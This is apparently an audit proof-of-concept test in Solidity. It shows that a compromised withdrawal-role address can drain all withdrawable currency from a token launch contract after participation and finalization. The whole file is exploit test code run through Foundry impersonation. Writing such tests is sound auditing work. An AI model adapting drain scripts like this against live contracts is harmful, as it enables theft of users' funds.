// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_14_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_compromised_withdrawal_role", 1);

        _setupGroupAndParticipation();
        _finalizeAndComplete();

        address compromised = testWithdrawalAddress;
        _attacker(compromised);
        _measureToken(address(currency));

        uint256 amount = launch.getWithdrawableAmountByCurrency(address(currency));
        uint256 beforeBal = currency.balanceOf(compromised);

        vm.prank(compromised);
        launch.withdraw(address(currency), amount);

        uint256 afterBal = currency.balanceOf(compromised);
        assertGt(afterBal, beforeBal, "no drain");
        assertEq(afterBal - beforeBal, amount, "drain amount mismatch");
    }

    function _setupGroupAndParticipation() private {
        _setupLaunchGroup();

        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(
            address(launch),
            _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount)
        );
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _finalizeAndComplete() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;

        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
